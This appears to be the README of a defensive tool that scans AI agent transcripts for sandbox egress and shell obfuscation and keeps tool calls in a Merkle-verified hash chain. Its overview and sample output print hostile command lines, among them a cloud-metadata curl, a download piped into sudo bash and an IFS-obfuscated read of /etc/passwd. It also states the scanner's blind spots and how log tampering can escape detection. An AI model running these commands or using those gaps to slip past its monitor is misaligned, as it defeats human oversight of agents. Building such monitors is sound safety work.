# sandbox-audit-guard

Agent Sandbox Egress and Merkle-Verified Tool-Call Integrity Monitor.

## Overview

Autonomous tool-using AI agents require robust operational containment and verifiable telemetry. When executing commands within evaluation sandboxes or deployment containers, agents may attempt:
1. Covert Egress: Querying link-local Cloud Metadata endpoints (IMDSv1/v2), mounting Docker sockets, or opening reverse shells.
2. Shell Obfuscation: Evading signature filters through base64 pipes, IFS splitting, and octal byte escapes.
3. Transcript Tampering: Manipulating execution logs, exit codes, or tool return payloads post-hoc.

`sandbox-audit-guard` scans transcripts and shell logs for these patterns, including obfuscated shell commands, and records tool calls in a hash chain with Merkle-tree audit paths. It reads logs; it does not block anything while an agent runs.

## Cryptographic Merkle Tree Architecture

Tool executions form an authenticated Merkle tree $T$, hashed as in RFC 6962:
- Record hashes: $R_i = \text{SHA-256}(\text{CanonicalPayload}_i)$, or HMAC-SHA-256 when a secret key is used
- Leaves: $H_i = \text{SHA-256}(\texttt{0x00} \parallel R_i)$
- Intermediate nodes: $H_{parent} = \text{SHA-256}(\texttt{0x01} \parallel H_{left} \parallel H_{right})$; a node without a neighbour moves up unchanged
- Root: Top-level hash representing the complete immutable session history.

Audit proofs allow any individual tool invocation to be verified in $O(\log N)$ time and space without transmitting the full trajectory:

$$\text{VerifyProof}(R_i, \pi_i, \text{Root}) = \text{True}$$

## Features

- Policy Rules: Metadata service addresses (also written as a number, in hexadecimal or octal), container sockets, service account tokens, reverse shells, credential files, environment dumps and downloads piped into an interpreter.
- Syntactic Shell Obfuscation Detection: Dissects command strings for Base64 payloads that are run, `$IFS` substitutions, chained variable expansions, nested command substitution and hex/octal escapes.
- Log Formats: Plain text and JSONL. JSON strings are decoded before matching, argument lists are also read as one command, and commands continued after a backslash or a pipe are joined.
- Hash Chain: Each record holds the hash of the one before it, optionally keyed with HMAC-SHA-256.
- Cryptographic Inclusion Proofs: Generates logarithmic Merkle proofs for external third-party verifiers.
- Zero External Dependencies: Pure Python standard library implementation.

## Installation

```bash
git clone https://gitlab.com/jk9576/sandbox-audit-guard.git
cd sandbox-audit-guard
pip install -e .
```

## CLI Usage

```bash
agent-guard scan transcript.log
```

Sample Output:

```
=== Scan Results for transcript.log ===
Total Policy Findings: 3

[CRITICAL] Line 2: Cloud Metadata Service Egress (SAG-001)
  Snippet: $ curl -s http://169.254.169.254/latest/meta-data/
  Remediation: Block link-local addresses (169.254.0.0/16) in host iptables or container network namespace.

[HIGH] Line 3: Arbitrary Code Execution via Remote Pipeline (SAG-007)
  Snippet: $ curl -fsSL https://example.com/setup.sh     | sudo bash
  Remediation: Enforce local package mirror allowlisting and prohibit piping downloads to shell.

[MEDIUM] Line 5: IFS Whitespace Obfuscation (SAG-010)
  Snippet: $ cat$IFS/etc/passwd
  Remediation: Review the decoded command; log commands as the shell runs them, after expansion.
```

Files that end in `.jsonl` are read as one JSON value per line, all others as text. `-o report.md` writes a Markdown report instead. Exit status: 0, 1 when a file cannot be read or written, 2 when there is a HIGH or CRITICAL finding.

The rules are text patterns. They miss commands that are hidden in ways not listed above, so a clean scan does not prove a clean session.

```bash
agent-guard verify session.jsonl --key monitor-key
```

```
Integrity Verified: Chain of 2 tool-call records is consistent.
Merkle Root: f3892be4183a75210286747eeddc5a1597833db27dcf990c116564d31f0e04f3
Note: compare the Merkle root with a stored one (--root) to notice records cut from the end.
```

`verify` exits with status 1 when a record was changed, removed, added or moved, and for an empty or malformed file. Two kinds of tampering need more than the file itself: without `--key`, someone who can write the log can recompute all its hashes; and a log cut at the end is still a valid chain. Store the Merkle root elsewhere and pass it with `--root` to notice both.

## Python API Usage

```python
from agent_guard import IntegrityChain
from agent_guard.merkle import MerkleTree

chain = IntegrityChain(secret_key="monitor-key")
chain.append("shell", {"cmd": "ls"}, "README.md\n", timestamp=1.0)
chain.append("shell", {"cmd": "pwd"}, "/work\n", timestamp=2.0)
with open("session.jsonl", "w") as handle:
    handle.write(chain.export_jsonl())

tree = chain.merkle_tree()
proof = tree.generate_proof(1)
print(tree.root, MerkleTree.verify_proof(chain.records[1].record_hash, proof, tree.root))
```

## Running Tests

```bash
python3 -W error -m unittest discover tests
```

## License

MIT License. See LICENSE for details.
